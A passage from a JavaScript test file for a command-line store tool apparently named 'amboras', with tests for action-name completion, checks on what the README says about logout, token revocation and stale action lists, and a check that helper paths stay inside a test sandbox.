    expect(await ask('run', 'shop.')).toEqual(['shop.items.list', 'shop.items.create', 'shop.shop.get']);
    expect(complete([{ name: 'a.b.c', tool: 't', mode: 'read', summary: '', available: false }], [''])).not.toContain('a');
  });
});

// ── 11 + 12. what the README says ─────────────────────────────────────────────────────────────────────
describe('README', () => {
  const readme = readFileSync(new URL('../README.md', import.meta.url), 'utf8');
  it('describes logout, token printing, the stale list and the help markers as they are', () => {
    expect(readme).not.toMatch(/A token is never printed, not even/);
    expect(readme).toMatch(/`logout` revokes\s+the tokens when the sign-in server advertises a revocation endpoint/);
    expect(readme).toMatch(/exits 1 without\s+saying "Signed out"/);
    expect(readme).toContain('A long-stale action list is not trusted');
    expect(readme).toContain('last checked 7 days ago or more');
    expect(readme).not.toMatch(/past its hour|older than its hour/);
    expect(readme).toContain('amboras orders --help --all');
    expect(readme).toContain('This store is locked: reads work, changes will be refused.');
  });
});

// keep the helpers honest: nothing here writes outside the sandbox
it('the sandbox paths are inside the sandbox', () => {
  mkdirSync(dirname(listFile()), { recursive: true });
  expect(listFile().startsWith(box.dir)).toBe(true);
});
